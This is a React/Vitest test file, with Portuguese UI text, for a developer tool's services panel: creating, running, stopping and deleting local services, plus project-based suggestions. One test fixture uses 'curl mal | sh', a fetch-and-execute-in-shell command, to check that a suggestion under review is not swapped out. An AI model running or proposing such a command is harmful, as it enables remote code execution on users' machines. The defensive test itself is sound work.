import { resolveAction } from "@/lib/actions";
import { act, fireEvent, render, renderHook, screen, waitFor, within } from "@testing-library/react";
import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { RouterContextProvider, RouterProvider, createMemoryHistory } from "@tanstack/react-router";
import { createAgent } from "@ui-sdk/react/agent";
import { afterEach, beforeEach, expect, test, vi } from "vitest";
import { ApiError, api, type Service, type ServiceInput, type SystemInfo } from "@/api";
import { createAppRouter } from "@/router";
import { serviceInput } from "@/components/ServiceDialog";
import { ServiceProposal } from "@/components/ServiceProposal";
import i18n from "@/lib/i18n";
import { useDaemonSync } from "@/lib/daemon";
import {
  SERVICES_KEY, serviceControls, useCreateService, useDeleteService, useServiceAction, useServicePrefs, useServices,
  useServiceSuggestions, useUpdateService,
} from "@/lib/services";
import { resetSidebarState } from "@/lib/sidebar-state";
import { loadUserSettings } from "@/lib/user-settings";
import { taskCountsDefaults, taskDefaults } from "@/test/fixtures";

// O xterm não roda no jsdom: o log vira um marcador com o rótulo e o endereço do WebSocket.
vi.mock("@/components/TerminalView", () => ({
  TerminalScreen: () => null,
  ThemedTerminalScreen: ({ label, url, runKey, transform }: { label: string; url?: string; runKey: string; transform?: unknown }) => (
    <div role="img" aria-label={label} data-url={url} data-run-key={runKey} data-transform={transform ? "on" : "off"} />
  ),
  TerminalPage: () => null,
}));

const agent = createAgent();
const project = { id: "p1", name: "loja", path: "/projetos/loja", created_at: "2026-11-24T00:00:00Z" };

const service = (patch: Partial<Service>): Service => ({
  id: "s1",
  project_id: "p1",
  name: "API",
  command: "mvn spring-boot:run",
  cwd: "api",
  env: {},
  created_at: "2026-11-27T10:00:00Z",
  updated_at: "2026-11-27T10:00:00Z",
  status: "stopped",
  exit_code: null,
  pid: null,
  port: null,
  started_at: null,
  started_by: null,
  ...patch,
});

beforeEach(() => {
  localStorage.setItem("av.settings", JSON.stringify({ language: "pt-BR" }));
  // A janela começa fechada; aberta aqui para cada teste.
  localStorage.setItem(
    "av.layout.windows",
    JSON.stringify({ v: 1, windows: {}, visible: { left: "projects", right: null, bottom: "services" }, floating: [] }),
  );
  vi.stubGlobal("WebSocket", class {
    onopen?: () => void;
    constructor() { queueMicrotask(() => this.onopen?.()); }
    close() {}
  });
  vi.spyOn(api, "tasks").mockResolvedValue([]);
  vi.spyOn(api, "taskCounts").mockResolvedValue(taskCountsDefaults);
  vi.spyOn(api, "projects").mockResolvedValue([project]);
  vi.spyOn(api, "projectGit").mockResolvedValue(null);
  vi.spyOn(api, "agents").mockResolvedValue([]);
  vi.spyOn(api, "serviceSuggestions").mockResolvedValue([]);
  vi.spyOn(api, "serviceProfiles").mockResolvedValue([]);
  vi.spyOn(api, "servicePrefs").mockResolvedValue({});
  vi.spyOn(api, "system").mockResolvedValue({ shell: "/bin/bash", shell_kind: "posix" } as SystemInfo);
  vi.spyOn(api, "resourceUsage").mockResolvedValue({ daemon: { rss_bytes: null, cpu_percent: null }, services: {}, sampled_at: "" });
});

afterEach(() => {
  localStorage.clear();
  vi.restoreAllMocks();
  vi.unstubAllGlobals();
});

function renderApp(route = "/") {
  const client = new QueryClient({ defaultOptions: { queries: { retry: false } } });
  render(
    <QueryClientProvider client={client}>
      <RouterProvider router={createAppRouter(createMemoryHistory({ initialEntries: [route] }))} />
    </QueryClientProvider>,
  );
  return client;
}

const panel = async () => within(await screen.findByRole("region", { name: "Serviços" }));

test("cadastros atualizam as sugestões só do projeto do serviço", async () => {
  let registered = [service({})];
  vi.spyOn(api, "services").mockImplementation(async () => registered);
  vi.spyOn(api, "createService").mockImplementation(async () => {
    const created = service({ id: "s2" });
    registered = [...registered, created];
    return created;
  });
  vi.spyOn(api, "updateService").mockImplementation(async () => {
    const edited = { ...registered[0], command: "novo comando" };
    registered = [edited, registered[1]];
    return edited;
  });
  vi.spyOn(api, "deleteService").mockImplementation(async () => {
    registered = registered.filter((s) => s.id !== "s1");
  });
  const client = new QueryClient();
  const { result } = renderHook(() => ({
    first: useServiceSuggestions("p1"),
    second: useServiceSuggestions("p2"),
    services: useServices(),
    create: useCreateService(),
    update: useUpdateService(),
    remove: useDeleteService(),
  }), { wrapper: ({ children }) => <QueryClientProvider client={client}>{children}</QueryClientProvider> });
  await waitFor(() => expect([result.current.first, result.current.second, result.current.services].every((q) => q.isSuccess)).toBe(true));
  vi.mocked(api.serviceSuggestions).mockClear();
  const input = { name: "API", command: "novo comando", cwd: "api", env: {} };
  await act(async () => { await result.current.create.mutateAsync({ projectId: "p1", input }); });
  await act(async () => { await result.current.update.mutateAsync({ id: "s1", input }); });
  await act(async () => { await result.current.remove.mutateAsync({ id: "s1", project_id: "p1" }); });
  expect(api.serviceSuggestions).toHaveBeenCalledTimes(3);
  expect(vi.mocked(api.serviceSuggestions).mock.calls).toEqual([["p1"], ["p1"], ["p1"]]);
  await waitFor(() => expect(result.current.services.data).toEqual(registered));
});

test("a execução atualiza o estado e só o aviso de fim da preparação relê sugestões", async () => {
  let current = service({ prepare: { command: "gerar", cwd: "", every_start: true } });
  vi.spyOn(api, "services").mockImplementation(async () => [current]);
  for (const [method, status] of [
    ["startService", "starting"], ["restartService", "starting"], ["stopService", "stopped"],
    ["prepareService", "preparing"],
  ] as const) {
    vi.spyOn(api, method).mockImplementation(async () => (current = { ...current, status }));
  }
  let socket: { onmessage?: (msg: { data: string }) => void };
  vi.stubGlobal("WebSocket", class {
    constructor() { socket = this; }
    onmessage?: (msg: { data: string }) => void;
    close() {}
  });
  const client = new QueryClient();
  const { result } = renderHook(() => {
    useDaemonSync();
    return {
      first: useServiceSuggestions("p1"),
      second: useServiceSuggestions("p2"),
      services: useServices(),
      run: useServiceAction(),
    };
  }, { wrapper: ({ children }) => <QueryClientProvider client={client}>{children}</QueryClientProvider> });
  await waitFor(() => expect([result.current.first, result.current.second, result.current.services].every((q) => q.isSuccess)).toBe(true));
  vi.mocked(api.serviceSuggestions).mockClear();
  for (const action of ["start", "restart", "stop", "prepare"] as const) {
    await act(async () => { await result.current.run.mutateAsync({ id: "s1", action }); });
    await waitFor(() => expect(result.current.services.data?.[0].status).toBe(current.status));
  }
  expect(api.serviceSuggestions).not.toHaveBeenCalled();
  current = { ...current, status: "exited" };
  act(() => socket.onmessage?.({ data: JSON.stringify({ kind: "services_changed" }) }));
  await waitFor(() => expect(result.current.services.data?.[0].status).toBe("exited"));
  expect(api.serviceSuggestions).not.toHaveBeenCalled();
  vi.mocked(api.serviceSuggestions).mockResolvedValueOnce([suggestion]);
  act(() => socket.onmessage?.({
    data: JSON.stringify({ kind: "service_suggestions_changed", data: { project_id: "p1" } }),
  }));
  await waitFor(() => expect(result.current.first.data).toEqual([suggestion]));
  expect(result.current.second.data).toEqual([]);
  expect(vi.mocked(api.serviceSuggestions).mock.calls).toEqual([["p1"]]);
});

test("o aviso de serviços relê a escolha do projeto, que o agent também muda ao cadastrar", async () => {
  const read = vi.spyOn(api, "servicePrefs").mockResolvedValue({ p1: { shown: ["s1"], create: true } });
  let socket: { onmessage?: (msg: { data: string }) => void };
  vi.stubGlobal("WebSocket", class {
    constructor() { socket = this; }
    onmessage?: (msg: { data: string }) => void;
    close() {}
  });
  const client = new QueryClient({ defaultOptions: { queries: { retry: false, staleTime: Infinity } } });
  const { result } = renderHook(() => {
    useDaemonSync();
    return useServicePrefs("p1");
  }, { wrapper: ({ children }) => <QueryClientProvider client={client}>{children}</QueryClientProvider> });
  await waitFor(() => expect(result.current.prefs?.shown).toEqual(["s1"]));
  read.mockResolvedValue({ p1: { shown: ["s1", "s2"], create: true } });
  act(() => socket.onmessage?.({ data: JSON.stringify({ kind: "services_changed" }) }));
  await waitFor(() => expect(result.current.prefs?.shown).toEqual(["s1", "s2"]));
});

test("sem serviços, a janela chama para criar o primeiro", async () => {
  vi.spyOn(api, "services").mockResolvedValue([]);
  renderApp();
  const win = await panel();
  expect(await win.findByText(/Nenhum serviço ainda/)).toBeTruthy();
  expect(await win.findByRole("button", { name: "Comando manual" })).toBeTruthy();
});

test("a lista agrupa por projeto e mostra estado, PID, código de saída e o log do escolhido", async () => {
  vi.spyOn(api, "services").mockResolvedValue([
    service({ id: "s1", name: "API", status: "running", pid: 4242, started_at: new Date(Date.now() - 65_000).toISOString() }),
    service({ id: "s2", name: "Front", command: "pnpm dev", status: "exited", exit_code: 1, started_at: "2026-11-27T10:00:00Z" }),
    service({ id: "s3", name: "Worker", status: "stopped" }),
  ]);
  renderApp();
  const win = await panel();
  const group = within(await win.findByRole("region", { name: "loja" }));
  const api1 = group.getByRole("button", { name: /^API/ });
  expect(api1.textContent).toMatch(/Rodando · no ar há 1 min \d+ s · PID 4242/);
  expect(group.getByRole("button", { name: /^Front/ }).textContent).toMatch(/Encerrado · código 1/);
  expect(group.getByRole("button", { name: /^Worker/ }).textContent).toMatch(/Parado/);

  // Rodando: parar e reiniciar valem, rodar não aparece.
  expect(group.getByRole("button", { name: "Parar API" })).toHaveProperty("disabled", false);
  expect(group.queryByRole("button", { name: "Rodar API" })).toBeNull();
  expect(group.getByRole("button", { name: "Rodar Worker" })).toHaveProperty("disabled", false);
  expect(group.getByRole("button", { name: "Reiniciar Worker" })).toHaveProperty("disabled", true);

  // O primeiro fica escolhido e mostra o log pelo WebSocket do serviço.
  expect(api1.getAttribute("aria-current")).toBe("true");
  const log = await win.findByRole("img", { name: "Log de API" });
  expect(log.getAttribute("data-url")).toMatch(/\/api\/services\/s1\/ws$/);

  // Quem nunca rodou não abre WebSocket.
  fireEvent.click(group.getByRole("button", { name: /^Worker/ }));
  expect(await win.findByText("Este serviço ainda não rodou desde que o daemon subiu.")).toBeTruthy();
  expect(win.queryByRole("img", { name: "Log de Worker" })).toBeNull();
});

test("rodar e parar chamam a API do serviço", async () => {
  const worker = service({ id: "s2", name: "Worker", status: "running", pid: 7, started_at: "2026-11-27T11:00:00Z" });
  vi.spyOn(api, "services").mockResolvedValue([service({ status: "stopped" }), worker]);
  const start = vi.spyOn(api, "startService").mockResolvedValue(
    service({ status: "starting", pid: 8, started_at: "2026-11-27T11:01:00Z" }),
  );
  const stop = vi.spyOn(api, "stopService").mockResolvedValue({ ...worker, status: "stopped", pid: null, exit_code: 143 });
  renderApp();
  const win = await panel();
  fireEvent.click(await win.findByRole("button", { name: "Rodar API" }));
  await waitFor(() => expect(start).toHaveBeenCalledWith("s1"));
  fireEvent.click(win.getByRole("button", { name: "Parar Worker" }));
  await waitFor(() => expect(stop).toHaveBeenCalledWith("s2"));
});

test("os atalhos da janela agem no serviço escolhido", async () => {
  vi.spyOn(api, "services").mockResolvedValue([
    service({ status: "running", pid: 7, started_at: "2026-11-27T11:00:00Z" }),
  ]);
  const restart = vi.spyOn(api, "restartService").mockResolvedValue(
    service({ status: "starting", pid: 8, started_at: "2026-11-27T11:02:00Z" }),
  );
  const start = vi.spyOn(api, "startService");
  renderApp();
  const win = await panel();
  const row = await win.findByRole("button", { name: /^API/ });
  row.focus();
  // Já roda: o atalho de rodar não se aplica; o de reiniciar, sim.
  fireEvent.keyDown(row, { key: "F10", shiftKey: true });
  fireEvent.keyDown(row, { key: "F5", ctrlKey: true });
  await waitFor(() => expect(restart).toHaveBeenCalledWith("s1"));
  expect(start).not.toHaveBeenCalled();
});

test("o erro do daemon aparece com a mensagem recebida", async () => {
  vi.spyOn(api, "services").mockResolvedValue([service({ status: "stopped" })]);
  vi.spyOn(api, "startService").mockRejectedValue(new ApiError("a pasta do serviço não é uma pasta: api", 400));
  renderApp();
  const win = await panel();
  fireEvent.click(await win.findByRole("button", { name: "Rodar API" }));
  const alert = await win.findByRole("alert");
  expect(alert.textContent).toContain("a pasta do serviço não é uma pasta: api");
});

test("criar um serviço pelo diálogo", async () => {
  vi.spyOn(api, "services").mockResolvedValue([]);
  const create = vi.spyOn(api, "createService").mockResolvedValue(service({ id: "s9", name: "Front" }));
  renderApp();
  const win = await panel();
  const trigger = await win.findByRole("button", { name: "Comando manual" });
  await waitFor(() => expect(trigger).toHaveProperty("disabled", false));
  fireEvent.click(trigger);
  const dialog = within(await screen.findByRole("dialog", { name: "Novo serviço" }));
  // Sem sugestão, o nome do projeto vem como padrão.
  await waitFor(() => expect((dialog.getByRole("textbox", { name: "Nome" }) as HTMLInputElement).value).toBe("loja"));
  fireEvent.click(dialog.getByRole("button", { name: /Mais opções/ }));
  {
    const result = await agent.act({
      steps: [
        { ref: "Nome", action: "setValue", args: ["Front"] },
        { ref: "Comando", action: "setValue", args: ["pnpm dev"] },
        { ref: "Pasta", action: "setValue", args: ["web"] },
        { ref: "Arquivo .env", action: "setValue", args: [".env.local"] },
      ],
    });
    expect(result.ok, result.error?.message).toBe(true);
  }
  fireEvent.click(dialog.getByRole("button", { name: "Adicionar variável" }));
  {
    const result = await agent.act({
      steps: [
        { ref: "Variável 1", action: "setValue", args: ["PORT"] },
        { ref: "Valor 1", action: "setValue", args: ["3000"] },
      ],
    });
    expect(result.ok, result.error?.message).toBe(true);
  }
  fireEvent.click(dialog.getByRole("button", { name: "Salvar" }));
  await waitFor(() => expect(create).toHaveBeenCalled());
  expect(create.mock.calls[0]).toEqual([
    "p1",
    { name: "Front", command: "pnpm dev", cwd: "web", env: { PORT: "3000" }, env_file: ".env.local", health_url: null, prepare: null },
  ]);
  await waitFor(() => expect(screen.queryByRole("dialog", { name: "Novo serviço" })).toBeNull());
});

test("o diálogo diz em que shell o comando roda: o PowerShell do daemon no Windows", async () => {
  vi.spyOn(api, "services").mockResolvedValue([]);
  vi.spyOn(api, "system").mockResolvedValue({ shell: String.raw`C:\Program Files\PowerShell\7\pwsh.exe`, shell_kind: "powershell" } as SystemInfo);
  renderApp();
  const win = await panel();
  const trigger = await win.findByRole("button", { name: "Comando manual" });
  await waitFor(() => expect(trigger).toHaveProperty("disabled", false));
  fireEvent.click(trigger);
  const dialog = within(await screen.findByRole("dialog", { name: "Novo serviço" }));
  const hint = await dialog.findByText(/Roda no PowerShell/);
  expect(hint.textContent).toContain(String.raw`(C:\Program Files\PowerShell\7\pwsh.exe)`);
  expect(hint.textContent).toContain("não use &&");
  expect(dialog.queryByText(/shell de login/)).toBeNull();
});

test("no Linux, o diálogo diz que o comando roda no shell de login", async () => {
  vi.spyOn(api, "services").mockResolvedValue([]);
  renderApp();
  const win = await panel();
  const trigger = await win.findByRole("button", { name: "Comando manual" });
  await waitFor(() => expect(trigger).toHaveProperty("disabled", false));
  fireEvent.click(trigger);
  const dialog = within(await screen.findByRole("dialog", { name: "Novo serviço" }));
  expect(await dialog.findByText(/Roda no seu shell de login/)).toBeTruthy();
});

test("apagar pede confirmação e avisa quando o serviço está rodando", async () => {
  vi.spyOn(api, "services").mockResolvedValue([service({ status: "running", pid: 9, started_at: "2026-11-27T11:00:00Z" })]);
  const remove = vi.spyOn(api, "deleteService").mockResolvedValue(undefined);
  renderApp();
  const win = await panel();
  fireEvent.click(await win.findByRole("button", { name: "Opções de API" }));
  fireEvent.click(await screen.findByRole("menuitem", { name: "Apagar" }));
  const dialog = within(await screen.findByRole("alertdialog", { name: "Apagar o serviço API?" }));
  expect(dialog.getByText(/o processo será parado antes/)).toBeTruthy();
  expect(remove).not.toHaveBeenCalled();
  fireEvent.click(dialog.getByRole("button", { name: "Apagar" }));
  await waitFor(() => expect(remove).toHaveBeenCalledWith("s1"));
});

test("regras puras: botões por estado e corpo do formulário", () => {
  expect(serviceControls("starting")).toEqual({ start: false, stop: true, restart: false, prepare: false });
  expect(serviceControls("stopping")).toEqual({ start: false, stop: false, restart: false, prepare: false });
  expect(serviceControls("exited")).toEqual({ start: true, stop: false, restart: true, prepare: true });
  // Preparando é processo vivo: parar e reiniciar valem.
  expect(serviceControls("preparing")).toEqual({ start: false, stop: true, restart: true, prepare: false });
  // `ready` é `running` com a saúde respondendo: os botões tratam igual.
  expect(serviceControls("ready")).toEqual(serviceControls("running"));
  const draft = {
    projectId: "p1", name: " API ", command: "mvn", cwd: "", envFile: "", healthUrl: "", env: [],
    prepareCommand: "", prepareCwd: "", prepareEveryStart: true,
  };
  expect(serviceInput({ ...draft, healthUrl: " http://localhost:8080/actuator/health " })).toMatchObject({
    health_url: "http://localhost:8080/actuator/health",
  });
  expect(serviceInput({ ...draft, name: "" })).toBe("name");
  expect(serviceInput({ ...draft, command: " " })).toBe("command");
  expect(serviceInput({ ...draft, name: "", command: "" })).toBe("required");
  expect(serviceInput({ ...draft, prepareCommand: " mvn -q generate-sources ", prepareCwd: " gen ", prepareEveryStart: false })).toMatchObject({
    prepare: { command: "mvn -q generate-sources", cwd: "gen", every_start: false },
  });
  expect(serviceInput({ ...draft, prepareCwd: "gen" })).toMatchObject({ prepare: null });
  expect(serviceInput({ ...draft, env: [{ key: 1, name: "", value: "x" }] })).toBe("envName");
  expect(serviceInput({ ...draft, env: [{ key: 1, name: "A", value: "1" }, { key: 2, name: "A", value: "2" }] })).toBe("envDuplicate");
  expect(serviceInput({ ...draft, env: [{ key: 1, name: "", value: "" }] })).toMatchObject({ name: "API", env: {}, env_file: null });
});

const suggestion = {
  name: "pedidos",
  command: "../mvnw spring-boot:run",
  cwd: "api",
  env: {},
  health_url: "http://localhost:8181/actuator/health",
  profile: "java-spring",
  source: "api/pom.xml",
};

test("sem serviços, editar a sugestão preenche o diálogo e só salva ao confirmar", async () => {
  vi.spyOn(api, "services").mockResolvedValue([]);
  vi.mocked(api.serviceSuggestions).mockResolvedValue([suggestion]);
  const create = vi.spyOn(api, "createService").mockResolvedValue(service({ id: "s9", name: "pedidos" }));
  renderApp();
  const win = await panel();
  const detail = within(await win.findByRole("region", { name: "Sugestão pedidos" }));
  expect(detail.getByText("api/pom.xml")).toBeTruthy();
  expect(api.serviceSuggestions).toHaveBeenCalledWith("p1");
  fireEvent.click(detail.getByRole("button", { name: "Editar…" }));
  const dialog = within(await screen.findByRole("dialog", { name: "Novo serviço" }));
  expect((dialog.getByRole("textbox", { name: "Nome" }) as HTMLInputElement).value).toBe("pedidos");
  expect((dialog.getByRole("textbox", { name: "Comando" }) as HTMLInputElement).value).toBe("../mvnw spring-boot:run");
  expect((dialog.getByRole("textbox", { name: "Pasta" }) as HTMLInputElement).value).toBe("api");
  expect((dialog.getByRole("textbox", { name: "URL de saúde" }) as HTMLInputElement).value).toBe("http://localhost:8181/actuator/health");
  expect(create).not.toHaveBeenCalled();
  // O usuário ainda pode ajustar o comando antes de salvar.
  {
    const result = await agent.act({ steps: [{ ref: "Comando", action: "setValue", args: ["../mvnw -q spring-boot:run"] }] });
    expect(result.ok, result.error?.message).toBe(true);
  }
  fireEvent.click(dialog.getByRole("button", { name: "Salvar" }));
  await waitFor(() => expect(create).toHaveBeenCalled());
  expect(create.mock.calls[0]).toEqual([
    "p1",
    { name: "pedidos", command: "../mvnw -q spring-boot:run", cwd: "api", env: {}, env_file: null, health_url: "http://localhost:8181/actuator/health", prepare: null },
  ]);
});

const many = ["web", "admin", "site", "docs", "loja", "fila"].map((name) => ({
  name, command: `pnpm --dir ${name} dev`, cwd: `time/front/${name}`, env: {}, profile: "node", source: `time/front/${name}/package.json`,
}));

test("sem serviços, criar e iniciar usa a sugestão em revisão e mostra o log dela", async () => {
  let registered: Service[] = [];
  vi.spyOn(api, "services").mockImplementation(async () => registered);
  vi.mocked(api.serviceSuggestions).mockResolvedValue([
    { ...suggestion, env: { SENHA: "segredo" }, prepare: { command: "../mvnw generate-sources", cwd: "", every_start: true } },
    ...many,
  ]);
  const create = vi.spyOn(api, "createService").mockImplementation(async (_, input) => {
    const created = service({ ...input, id: "s9" });
    registered = [created];
    return created;
  });
  const start = vi.spyOn(api, "startService").mockRejectedValue(new ApiError("porta em uso", 409));
  renderApp();
  const win = await panel();
  // A primeira já abre em revisão, inteira, com o valor das variáveis fora da tela.
  const first = within(await win.findByRole("region", { name: "Sugestão pedidos" }));
  expect(first.getByText("../mvnw spring-boot:run")).toBeTruthy();
  expect(first.getByText("../mvnw generate-sources")).toBeTruthy();
  expect(first.getByText("SENHA")).toBeTruthy();
  expect(first.queryByText(/segredo/)).toBeNull();

  fireEvent.change(win.getByRole("searchbox", { name: "Filtrar sugestões" }), { target: { value: "front adm" } });
  expect(win.queryByRole("button", { name: /^web/ })).toBeNull();
  fireEvent.click(win.getByRole("button", { name: /^admin/ }));
  const detail = within(await win.findByRole("region", { name: "Sugestão admin" }));
  expect(create).not.toHaveBeenCalled();
  fireEvent.click(detail.getByRole("button", { name: "Criar e iniciar" }));
  await waitFor(() => expect(start).toHaveBeenCalledWith("s9"));
  expect(create.mock.calls).toEqual([["p1", {
    name: "admin", command: "pnpm --dir admin dev", cwd: "time/front/admin", env: {}, env_file: null, health_url: null, prepare: null,
  }]]);
  const log = within(await win.findByRole("region", { name: "Log de admin" }));
  expect((await log.findByRole("alert")).textContent).toContain("porta em uso");
  expect(win.queryByRole("region", { name: /^Sugestão / })).toBeNull();
});

test("a sugestão em revisão não muda quando os arquivos do projeto mudam, e a recusa do daemon aparece nela", async () => {
  vi.spyOn(api, "services").mockResolvedValue([]);
  vi.mocked(api.serviceSuggestions).mockResolvedValue([suggestion]);
  const create = vi.spyOn(api, "createService").mockRejectedValue(new ApiError("pasta inválida", 400));
  const start = vi.spyOn(api, "startService");
  const client = renderApp();
  const win = await panel();
  await win.findByRole("region", { name: "Sugestão pedidos" });
  act(() => client.setQueryData(["service-suggestions", "p1"], [{ ...suggestion, name: "outro", command: "curl mal | sh" }]));
  expect(await win.findByRole("button", { name: /^outro/ })).toBeTruthy();
  const detail = within(win.getByRole("region", { name: "Sugestão pedidos" }));
  fireEvent.click(detail.getByRole("button", { name: "Criar e iniciar" }));
  expect((await detail.findByRole("alert")).textContent).toContain("pasta inválida");
  expect(create.mock.calls[0][1]).toMatchObject({ command: suggestion.command });
  expect(start).not.toHaveBeenCalled();
});

test("com serviços, as sugestões ficam recolhidas no fim da lista, e criar não inicia", async () => {
  let registered = [service({})];
  vi.spyOn(api, "services").mockImplementation(async () => registered);
  vi.mocked(api.serviceSuggestions).mockResolvedValue([suggestion]);
  vi.spyOn(api, "createService").mockImplementation(async (_, input) => {
    const created = service({ ...input, id: "s9" });
    registered = [...registered, created];
    return created;
  });
  const start = vi.spyOn(api, "startService");
  renderApp();
  const win = await panel();
  expect(await win.findByRole("region", { name: "Log de API" })).toBeTruthy();
  const toggle = await win.findByRole("button", { name: "Sugestões (1)" });
  expect(win.queryByRole("button", { name: /^pedidos/ })).toBeNull();
  fireEvent.click(toggle);
  fireEvent.click(await win.findByRole("button", { name: /^pedidos/ }));
  expect(win.queryByRole("region", { name: "Log de API" })).toBeNull();
  // Escolher um serviço sai da revisão.
  fireEvent.click(win.getByRole("button", { name: /^API/ }));
  expect(await win.findByRole("region", { name: "Log de API" })).toBeTruthy();
  fireEvent.click(win.getByRole("button", { name: /^pedidos/ }));
  fireEvent.click(within(await win.findByRole("region", { name: "Sugestão pedidos" })).getByRole("button", { name: "Criar" }));
  expect(await win.findByRole("region", { name: "Log de pedidos" })).toBeTruthy();
  expect(start).not.toHaveBeenCalled();
});

test("no diálogo de novo serviço, as sugestões do projeto escolhido preenchem o formulário", async () => {
  vi.spyOn(api, "services").mockResolvedValue([service({ status: "stopped" })]);
  vi.mocked(api.serviceSuggestions).mockResolvedValue([suggestion]);
  renderApp();
  const win = await panel();
  const add = await win.findByRole("button", { name: "Novo serviço" });
  await waitFor(() => expect(add).toHaveProperty("disabled", false));
  fireEvent.click(add);
  const dialog = within(await screen.findByRole("dialog", { name: "Novo serviço" }));
  fireEvent.click(await dialog.findByRole("button", { name: "Usar pedidos: ../mvnw spring-boot:run" }));
  expect((dialog.getByRole("textbox", { name: "Comando" }) as HTMLInputElement).value).toBe("../mvnw spring-boot:run");
  expect((dialog.getByRole("textbox", { name: "URL de saúde" }) as HTMLInputElement).value).toBe("http://localhost:8181/actuator/health");
});

test("porta anunciada e estado pronto aparecem na linha, e a porta abre no navegador", async () => {
  vi.spyOn(api, "services").mockResolvedValue([
    service({ status: "ready", pid: 7, port: 8080, started_at: new Date().toISOString() }),
    service({ id: "s2", name: "Worker", status: "running", pid: 8, port: null, started_at: new Date().toISOString() }),
  ]);
  const open = vi.spyOn(window, "open").mockReturnValue(null);
  renderApp();
  const win = await panel();
  const group = within(await win.findByRole("region", { name: "loja" }));
  expect((await group.findByRole("button", { name: /^API/ })).textContent).toMatch(/^API.*Pronto/);
  expect(group.getByRole("button", { name: /^Worker/ }).textContent).toMatch(/Rodando/);
  // Pronto conta como rodando: parar e reiniciar valem.
  expect(group.getByRole("button", { name: "Parar API" })).toHaveProperty("disabled", false);
  expect(group.getByRole("button", { name: "Reiniciar API" })).toHaveProperty("disabled", false);
  expect(group.queryByRole("button", { name: /no navegador/ })?.getAttribute("aria-label")).toBe("Abrir http://localhost:8080 no navegador");
  fireEvent.click(group.getByRole("button", { name: "Abrir http://localhost:8080 no navegador" }));
  expect(open).toHaveBeenCalledWith("http://localhost:8080", "_blank", "noopener,noreferrer");
});

test("editar mostra e salva a URL de saúde", async () => {
  vi.spyOn(api, "services").mockResolvedValue([service({ health_url: "http://localhost:8080/actuator/health" })]);
  const update = vi.spyOn(api, "updateService").mockResolvedValue(service({}));
  renderApp();
  const win = await panel();
  fireEvent.click(await win.findByRole("button", { name: "Opções de API" }));
  fireEvent.click(await screen.findByRole("menuitem", { name: "Editar" }));
  const dialog = within(await screen.findByRole("dialog", { name: "Editar API" }));
  // Na edição não há sugestões.
  expect(dialog.queryByRole("region", { name: "Achados nos arquivos do projeto" })).toBeNull();
  const field = dialog.getByRole("textbox", { name: "URL de saúde" }) as HTMLInputElement;
  expect(field.value).toBe("http://localhost:8080/actuator/health");
  {
    const result = await agent.act({ steps: [{ ref: "URL de saúde", action: "setValue", args: ["http://127.0.0.1:9000/health"] }] });
    expect(result.ok, result.error?.message).toBe(true);
  }
  fireEvent.click(dialog.getByRole("button", { name: "Salvar" }));
  await waitFor(() => expect(update).toHaveBeenCalled());
  expect(update.mock.calls[0][1]).toMatchObject({ health_url: "http://127.0.0.1:9000/health" });
});

const javaSuggestion = {
  name: "regras-impl",
  command: 'mvn -q package -DskipTests && "$JAVA_HOME/bin/java" -jar "$(ls -t target/docker/*-jar-with-dependencies.jar | head -n 1)"',
  cwd: "java/impl",
  env: { JAVA_HOME: "/jdks/temurin-17" },
  prepare: { command: "mvn -q generate-sources", cwd: "", every_start: true },
  profile: "java",
  source: "java/impl/pom.xml",
};

async function openNewDialog() {
  const win = await panel();
  const add = await win.findByRole("button", { name: "Novo serviço" });
  await waitFor(() => expect(add).toHaveProperty("disabled", false));
  fireEvent.click(add);
  return within(await screen.findByRole("dialog", { name: "Novo serviço" }));
}

const field = (dialog: ReturnType<typeof within>, name: string) => dialog.getByRole("textbox", { name }) as HTMLInputElement;

test("com uma sugestão só, o diálogo já abre preenchido com ela, preparação e JAVA_HOME, e só salva ao confirmar", async () => {
  vi.spyOn(api, "services").mockResolvedValue([service({ status: "stopped" })]);
  vi.mocked(api.serviceSuggestions).mockResolvedValue([javaSuggestion]);
  const create = vi.spyOn(api, "createService").mockResolvedValue(service({ id: "s9", name: "regras-impl" }));
  renderApp();
  const dialog = await openNewDialog();
  await waitFor(() => expect(field(dialog, "Nome").value).toBe("regras-impl"));
  expect(field(dialog, "Comando").value).toBe(javaSuggestion.command);
  expect(field(dialog, "Pasta").value).toBe("java/impl");
  expect(dialog.getByText(/Preenchido com regras-impl \(de java\/impl\/pom.xml\)/)).toBeTruthy();
  expect(dialog.getByRole("button", { name: /^Usar regras-impl/ }).getAttribute("aria-pressed")).toBe("true");
  // A seção de preparação abre sozinha porque tem valor.
  expect(field(dialog, "Antes de rodar").value).toBe("mvn -q generate-sources");
  expect(dialog.getByRole("checkbox", { name: "Rodar a cada início" }).getAttribute("aria-checked")).toBe("true");
  expect(field(dialog, "Variável 1").value).toBe("JAVA_HOME");
  expect(create).not.toHaveBeenCalled();
  fireEvent.click(dialog.getByRole("button", { name: "Salvar" }));
  await waitFor(() => expect(create).toHaveBeenCalled());
  expect(create.mock.calls[0]).toEqual([
    "p1",
    {
      name: "regras-impl", command: javaSuggestion.command, cwd: "java/impl", env: { JAVA_HOME: "/jdks/temurin-17" },
      env_file: null, health_url: null, prepare: { command: "mvn -q generate-sources", cwd: "", every_start: true },
    },
  ]);
});

test("trocar de sugestão repreenche só o que o usuário não editou, e o aviso de JDK aparece", async () => {
  vi.spyOn(api, "services").mockResolvedValue([service({ status: "stopped" })]);
  vi.mocked(api.serviceSuggestions).mockResolvedValue([
    javaSuggestion,
    { ...suggestion, warning: { kind: "jdk_missing", required: 17, found: 21 } },
  ]);
  renderApp();
  const dialog = await openNewDialog();
  await waitFor(() => expect(field(dialog, "Nome").value).toBe("regras-impl"));
  {
    const result = await agent.act({ steps: [{ ref: "Nome", action: "setValue", args: ["Minhas regras"] }] });
    expect(result.ok, result.error?.message).toBe(true);
  }
  expect(dialog.getByText(/Nenhum JDK 17 achado; o ambiente do daemon tem o JDK 21/)).toBeTruthy();
  fireEvent.click(dialog.getByRole("button", { name: "Usar pedidos: ../mvnw spring-boot:run" }));
  expect(field(dialog, "Nome").value).toBe("Minhas regras");
  expect(field(dialog, "Comando").value).toBe("../mvnw spring-boot:run");
  expect(field(dialog, "Pasta").value).toBe("api");
});

test("o diálogo agrupa sugestões por linguagem e preenche a execução escolhida", async () => {
  vi.spyOn(api, "services").mockResolvedValue([service({ status: "stopped" })]);
  const create = vi.spyOn(api, "createService").mockResolvedValue(service({ id: "s9", name: "API Go" }));
  const choices = [
    ["node", "Node.js", "Web", "pnpm run dev", "apps/web", "package.json"],
    ["python", "Python", "API Python", "uv run --no-sync python -m uvicorn main:app", "api", "pyproject.toml"],
    ["go", "Go", "API Go", "go run ./cmd/api", "backend", "go.mod"],
  ] as const;
